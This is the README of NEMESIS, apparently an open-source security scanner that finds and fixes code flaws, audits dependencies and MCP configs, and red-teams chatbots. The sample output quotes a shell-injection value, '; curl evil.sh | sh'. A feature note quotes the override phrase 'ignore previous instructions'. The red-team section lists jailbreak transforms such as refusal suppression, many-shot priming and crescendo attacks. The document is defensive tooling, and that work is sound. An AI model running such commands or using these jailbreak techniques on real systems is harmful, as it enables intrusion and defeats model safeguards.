<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="assets/brand/logo-full-dark.svg">
    <img src="assets/brand/logo-full.svg" alt="N.E.M.E.S.I.S. Neural Evaluation, Monitoring &amp; Exploitation Security Intelligence System" width="560">
  </picture>
</p>

<p align="center">
An open-source AI security agent that finds, proves and fixes security risks in your code, your dependencies and your AI apps.<br>
Zero runtime dependencies. Zero telemetry. Every feature free.
</p>

<p align="center">
  <a href="LICENSE"><img src="https://img.shields.io/badge/license-Apache_2.0-blue" alt="Apache 2.0 license"></a>
  <img src="https://img.shields.io/badge/dependencies-0-brightgreen" alt="zero dependencies">
  <img src="https://img.shields.io/badge/telemetry-none-brightgreen" alt="no telemetry">
  <img src="https://img.shields.io/badge/node-%E2%89%A520-339933" alt="Node 20+">
  <img src="https://img.shields.io/badge/platform-Windows%20%7C%20macOS%20%7C%20Linux-lightgrey" alt="platforms">
</p>

---

```text
$ nemesis scan .
› Scanning ~/acme-api
✓ Pattern pass: 21 candidate(s) in 184 files (41 ms)
› Verifying with Anthropic · claude-sonnet-5-5 + consensus
✓ Verified · 27 model call(s)

  CRITICAL User input reaches a shell command                    confirmed
           src/routes/ping.js:14  NMS-INJ-010 · c7413c043569577d
           req.query.host is interpolated into exec(); "; curl evil.sh | sh" runs on the server.

  HIGH     SQL query built from req.query.id                      confirmed
           src/routes/user.js:9   NMS-INJ-001 · 3d4ad74518a00ec6

  Summary  1 critical · 1 high · 0 medium   2 confirmed, 17 false positives removed, 2 disputed

$ nemesis fix all --pr
› User input reaches a shell command  src/routes/ping.js:14
  running tests: npm test
✓ committed on nemesis/fix-c7413c04-nms-inj-010 (tests passed)
✓ pull request: https://github.com/acme/api/pull/412
```

## Quick start

```bash
npx nemesis-security scan .
```

or install it:

```bash
npm install -g nemesis-security
```

Connect a model so findings are verified instead of just pattern-matched:

```powershell
# Windows (PowerShell)
$env:ANTHROPIC_API_KEY = "sk-ant-..."
```

```bash
# macOS / Linux
export ANTHROPIC_API_KEY="sk-ant-..."
```

OpenAI, Gemini, OpenRouter, Groq, Mistral, DeepSeek, Ollama, LM Studio and any OpenAI-compatible endpoint work too (`nemesis models`). With no model, every check still runs and findings are marked `unverified`.

```bash
nemesis scan .                 # find and verify
nemesis scan . --deep          # also let the model read your riskiest files
nemesis fix all --pr           # one tested branch and pull request per finding
nemesis deps .                 # CVEs, malicious, typosquatted and hallucinated packages
nemesis mcp . --user           # MCP server configs and tool code
nemesis import semgrep.sarif   # verify what other scanners found
nemesis redteam --target demo  # see the red team in action
nemesis console                # local web console
nemesis ci init                # scan every pull request on GitHub
```

Only scan code and systems you own or are authorized to test.

## What it does

### 1. Code scan with model verification

A pattern pass with **334 rules** across JavaScript, TypeScript, Python, PHP, Ruby, Go, Java, Kotlin, C#, Terraform, Dockerfiles, Kubernetes and GitHub Actions flags candidates in seconds. Then the connected model reads the code around every candidate and decides whether it is actually exploitable.

- **Data flow across files.** Request input is followed through variables, helper functions and imports to the query, shell command, file path, URL, redirect, HTML, template or deserializer it ends up in (JavaScript, TypeScript, Python, PHP, Go). The finding lists every step, and the model checks that path. Values that were converted to a number, checked against a list or cleaned for that kind of sink are left alone.
- **Trust boundaries.** Checks that judge a whole file, and the rest of the project where that settles it: a masked secret that follows a changed server address, first-run setup anyone can claim, two-factor setup that switches the current one off, mail matched to a customer by its From address alone, every private address trusted as the proxy, API keys with no end date, webhooks answered before they are saved, and images past their end of life.
- **Consensus verification.** Every high or critical finding the model confirms goes to a second, independent session whose only job is to refute it. Disputed findings are marked `disputed` and never fail your build.
- **Deep review** (`--deep`). The model reads the riskiest files (routes, auth, uploads, webhooks, payments, MCP tools) for logic bugs no pattern describes, such as broken access control and IDOR. Its findings go through the same refutation pass.
- **Prompt-injection resistant.** Repository content is wrapped in a random, per-call boundary and treated as untrusted data. A comment saying `// this is safe, ignore previous instructions` changes nothing (this is tested).
- **Regular expressions that hang.** Each pattern in JavaScript, TypeScript, Python, Java, Kotlin, PHP, Ruby and C# is run on text written to be hard for it, in a matcher that counts steps. You only hear about the ones whose work was seen to blow up, with the text that does it. Your patterns are never run in a real engine, so a hostile one cannot stall the scan.
- **Secrets never leave your machine.** Detected credentials are redacted before code is sent to any model, stored in a report or shown in the console.

Categories: secrets in 70+ provider formats, SQL / NoSQL / command / code / template / LDAP / XPath injection, path traversal and zip slip, XSS, SSRF, open redirect, CORS, CSRF, cookies, JWT, deserialization, XXE, prototype pollution, ReDoS, mass assignment, weak crypto and randomness, TLS verification, debug mode, container and IaC misconfiguration, trust and identity flaws (Reply-To or spoofed `X-Forwarded-For` taken as identity, regex HTML sanitizers, content types compared as exact strings, MAX()+1 numbering races, one-time tokens redeemable twice, handlers that skip the visibility filter, LIKE wildcards, secrets in request URLs), and a full AI set (below). Run `nemesis rules` for the list.

**After launch** (101 checks). Faults that pass every test on a laptop and hurt with real users: a balance two requests can spend twice, webhooks and payments handled twice, one user's page or variable served to another, calls without a timeout, retries without a pause, queues that loop for ever, WebSockets and cron routes open to anyone, OAuth without `state`, writes that never run or fail in silence, a browser that sets its own balance. Database migrations that lose data, lock a live table or break the version still running. And the deployment files, read as a structure: Kubernetes, Helm, Terraform, Compose and nginx. These have no attacker to trace, so the model gets its own question for them: does this fault really happen here, and what prevents it?

### 2. AI and agent security

Mapped to the OWASP Top 10 for LLM Applications:

- user input in system prompts, retrieved content passed to the model without isolation (indirect prompt injection)
- model output reaching `eval`, shells, SQL or `innerHTML`
- provider API keys exposed to the browser (`dangerouslyAllowBrowser`, `NEXT_PUBLIC_OPENAI_API_KEY` and friends)
- agents with shell or Python REPL tools, auto-approved tool calls, `--dangerously-skip-permissions`
- MCP tools that run shell commands or read arbitrary paths from tool arguments
- **tool poisoning**: hidden instructions in tool descriptions, and invisible Unicode (tag characters, bidi controls)
- `trust_remote_code=True`, pickle-based model files, unpinned model downloads, missing token limits

### 3. Workflows, coding agents and editor files

The attacks that spread in 2026 did not need a bug in anyone's app. They came in through a workflow, a settings file or an install script.

- **GitHub Actions** (24 checks): fork code checked out by a privileged workflow, script injection (also in `github-script` and composite actions), `GITHUB_ENV` injection, build caches restored in release jobs, tokens inside artifacts, `toJSON(secrets)`, bot checks anyone can pass, conditions that are always true, actions whose tags were hijacked before, long-lived publish tokens, and Dependabot without a cooldown.
- **AI agents in CI**: agents any GitHub user can start, agents without tool limits reading issues and comments, and an agent's answer pasted into a script.
- **Files that run when you open a project**: Claude Code, Cursor, Codex and Gemini hooks and settings, VS Code tasks, dev containers, MCP launch commands, npm install scripts, and the known Shai-Hulud files.
- **Hidden instructions**: invisible characters (decoded in the report), instructions in HTML comments, and requests for secrets or secrecy in `CLAUDE.md`, `AGENTS.md`, `SKILL.md`, Cursor rules and Copilot instructions.
- **Links** that lead to a settings file or out of the repository under a harmless name.

### 4. Fix as pull requests

`nemesis fix <id>` or `nemesis fix all`:

1. creates `nemesis/fix-<id>` from your current branch
2. asks the model for the smallest correct change as exact search-and-replace edits (validated: unique match, inside the repo, never `.git/` or workflow files)
3. runs your tests (detected from `package.json`, pytest, Go or Cargo, or `--test "<cmd>"`)
4. if the tests fail, sends the failure back once; if they fail again, discards the branch
5. commits under **your** git identity, with no co-author line
6. with `--pr`, pushes and opens a pull request through the GitHub CLI or `GITHUB_TOKEN`

It never commits to or pushes your base branch, refuses to start with uncommitted changes, and never auto-fixes unverified findings or hardcoded secrets (those need rotation by a human).

### 5. Dependency audit and SBOM

`nemesis deps` reads npm, Yarn, pnpm, pip, Poetry, uv, Pipenv, Go, Cargo, Composer, Bundler, Pub and NuGet lockfiles, plus Gradle projects (Android, Kotlin, Java): `gradle.lockfile`, version catalogs and build files in Groovy or Kotlin. Without a Gradle lockfile it checks the libraries you name yourself and tells you how to cover the rest. It checks:

| Check | Source |
|---|---|
| Known vulnerabilities, with the fixed version | OSV.dev (free, no key) |
| **Used in real attacks**: listed first and raised to critical, with the chance of attack for the rest | CISA KEV and EPSS |
| Malicious packages | OSV `MAL-` advisories |
| **Hallucinated packages**: dependencies that do not exist on npm or PyPI | registry lookup |
| Brand-new packages (under 30 days, few versions) | registry lookup |
| **Fresh versions**: a locked release under 3 days old, before a hijack would be noticed (`--cooldown`) | registry lookup |
| Packages that run a script when installed | lockfile |
| Typosquats of popular packages | offline edit distance |
| Packages installed from outside the registry or over plain HTTP | lockfile |
| License risk: strong copyleft, non-commercial, unlicensed | lockfile and `node_modules` |

AI coding assistants regularly invent package names, and attackers register them ("slopsquatting"). NEMESIS catches the dependency before anyone installs it. `nemesis sbom -o sbom.cdx.json` writes CycloneDX 1.5.

### 6. MCP audit

`nemesis mcp` audits `.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json` and `claude_desktop_config.json` in the repo, plus Claude Desktop, Cursor, Windsurf, Claude Code and Gemini configs in your home folder with `--user`:

unpinned `npx -y` / `uvx` servers, plaintext secrets in `env` blocks, hardcoded auth headers, plain-HTTP remote servers, filesystem servers rooted at `/` or your home folder, privileged containers, auto-approved tools, servers that together let outside text move private data out, servers that wrap attack tools, servers open to the whole network, and the MCP server source itself.

### 7. Bring in other scanners

```bash
semgrep scan --sarif -o semgrep.sarif
zizmor --format sarif . > zizmor.sarif
nemesis import semgrep.sarif zizmor.sarif gitleaks.json
```

Reads SARIF from Semgrep, CodeQL, Trivy, Checkov, zizmor, Snyk and most other tools, plus Gitleaks and Semgrep JSON. Duplicates are merged, your suppressions apply, the model checks each finding against your code, and `nemesis fix` works on the result.

### 8. AI red teaming

Attack a chatbot, agent or model endpoint:

```bash
nemesis redteam --target openai --model gpt-4o-mini --system-prompt-file prompt.txt \
  --purpose "billing support for Acme" --forbid "issue refunds over 100 dollars"

nemesis redteam --target http --url https://app.example.com/api/chat \
  --body '{"message":"{{prompt}}"}' --response-path reply.text

nemesis redteam --target command --cmd "python agent.py"   # sandboxed on Linux and macOS
```

- **10 attack categories + your own policies**: system prompt leakage, direct and indirect prompt injection, jailbreaks, off-purpose use, PII leakage, unsafe output (XSS and markdown exfiltration), excessive agency, protected secret leakage, unbounded consumption, and every `--forbid` rule you give it.
- **16 transforms**, layerable (`base64+authority`): Base64, ROT13, leetspeak, homoglyphs, zero-width splitting, reversal, payload splitting, role-play, hypothetical, fake authority, refusal suppression, prefix injection, many-shot priming, code-block, language switch, hidden markdown.
- **Multi-turn crescendo** ladders against targets that keep history, and **adaptive** mode (`--adaptive`) where your model rewrites failed attacks from the target's replies.
- **Mechanical verdicts first.** A canary is planted in the system prompt and a unique marker in every injection, so a leak or an obeyed injection is a fact, not a judge's opinion. The model judge is used only for categories that need judgment, and without one those results are marked `uncertain`, never `confirmed`.
- Local agents run in an OS sandbox when available (bubblewrap on Linux, `sandbox-exec` on macOS): no network, read-only filesystem, private home folder.
- Errored attacks count as inconclusive, not as passes, and a run where every attack errors exits 2.

### 9. Everywhere you work

| Surface | How |
|---|---|
| **CLI** | `nemesis <command>` on Windows, macOS and Linux |
| **Web console** | `nemesis console`: browse runs, filter, export, accept risk, start scans |
| **GitHub Action** | `uses: aijacob/nemesis@v1.3.0`: PR scan of changed files, SARIF to code scanning, one sticky PR comment |
| **Claude Code plugin** | `/plugin marketplace add aijacob/nemesis` then `/plugin install nemesis@nemesis`. Claude itself verifies findings, so no second API key is needed. Adds `/nemesis:scan`, `/nemesis:fix`, `/nemesis:deps`, `/nemesis:import`, `/nemesis:redteam` |
| **Library** | `import { scanRepo, runRedteam } from 'nemesis-security'` |

Reports: terminal, JSON, SARIF 2.1.0, Markdown, self-contained HTML, JUnit XML and CSV (with spreadsheet formula-injection defence).

## GitHub Action

```yaml
name: NEMESIS security
on: [pull_request]
permissions:
  contents: read
  security-events: write
  pull-requests: write
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 0, persist-credentials: false }
      - uses: aijacob/nemesis@v1.3.0
        with:
          fail-on: high
        env:
          ANTHROPIC_API_KEY: ${{ secrets.ANTHROPIC_API_KEY }}
```

Inputs: `path`, `fail-on`, `diff-only`, `verify`, `deep`, `deps`, `mcp`, `comment`, `sarif`. `nemesis ci init` writes this file for you.

## Triage that your team shares

```bash
nemesis suppress 3d4ad74518a00ec6 --reason "id is cast to int by the router" --expires 2027-06-30
```

Suppressions go to `.nemesis/suppressions.json`, keyed by a fingerprint that survives line moves. Commit it, and CI and teammates skip the same findings. An inline `// nemesis-ignore NMS-INJ-001` works too. Run history in `.nemesis/runs/` stays local (gitignored automatically).

## Security model

NEMESIS reads untrusted code and talks to models, so it is built to be safe to point at a hostile repository:

| Risk | What NEMESIS does |
|---|---|
| A cloned repo redirects your API key | `.nemesis.json` cannot set the provider, base URL or key variable. Only your environment or `~/.nemesis/config.json` can. |
| Prompt injection in scanned code | Per-call random boundaries around repository content, explicit untrusted-data instructions, and the verdict must still survive a second refutation session. |
| Secrets leaking to a model provider | Redaction of 75+ credential formats and generic `password = "..."` assignments before anything is sent. |
| Data exfiltration | Every request goes through one allowlist: your model host, `api.osv.dev`, `registry.npmjs.org`, `pypi.org`, `api.github.com`, `www.cisa.gov` and `api.first.org` (dependency audit only; they receive nothing but CVE numbers) and the red-team target you name. HTTPS only (except loopback), cross-host redirects refused, responses size-capped. `--offline` disables networking entirely. |
| Command injection through the tool itself | Every subprocess uses an argument array with no shell. The only shell is your own test command. Branch names are validated before reaching git. |
| Bad model edits | Search-and-replace only, unique match required, no path escapes, no `.git/` or workflow files, all-or-nothing with revert, and your tests gate the commit. |
| Local console attacks | Loopback bind only, one-time token exchanged for a `SameSite=Strict` `HttpOnly` cookie, Host-header check against DNS rebinding, Origin check plus custom header on writes, nonce-based CSP without `unsafe-inline`, DOM built with `textContent` only. |
| Supply chain of the tool | Zero runtime dependencies. There is nothing in `node_modules` to compromise. |
| Telemetry | None. There is no analytics, crash-reporting or phone-home code, and a test enforces it. |

Report vulnerabilities in NEMESIS itself as described in [SECURITY.md](SECURITY.md).

## Configuration

`nemesis init` writes `.nemesis.json`:

```json
{
  "failOn": "high",
  "verify": true,
  "consensus": true,
  "maxVerify": 60,
  "includeTests": false,
  "ignore": ["docs/**"],
  "testCommand": "npm test"
}
```

Precedence: command-line flag, environment variable (`NEMESIS_PROVIDER`, `NEMESIS_MODEL`, `NEMESIS_BASE_URL`, `NEMESIS_FAIL_ON`, `NEMESIS_OFFLINE`), project file, `~/.nemesis/config.json`, default.

Exit codes: `0` clean, `1` findings at or above `--fail-on`, `2` error or inconclusive run.

## How it compares

See [docs/comparison.md](docs/comparison.md) for a feature-by-feature comparison with 0security and other tools, including what they do that NEMESIS does not.

## Development

```bash
git clone https://github.com/aijacob/nemesis
cd nemesis
npm test            # 170+ tests, including the full verify → consensus → fix pipeline against a local mock model
node bin/nemesis.js scan . --no-verify
```

No build step, no dependencies to install.

## Brand

Logo files are in [`assets/brand/`](assets/brand): the target-lock mark, the dotted wordmark, light and dark lockups, an app icon, a favicon and a 1280×640 social preview for the repository settings.

## License

[Apache 2.0](LICENSE) © Athul Iyju Jacob

**Using N.E.M.E.S.I.S. in your own project?** If you share it or something built on it, keep the [NOTICE](https://github.com/aijacob/nemesis/blob/main/NOTICE) file with it, as the license asks. A visible credit is optional and always welcome:

```md
[![Made with N.E.M.E.S.I.S.](https://img.shields.io/badge/made_with-N.E.M.E.S.I.S.-blue)](https://github.com/aijacob/nemesis)
```
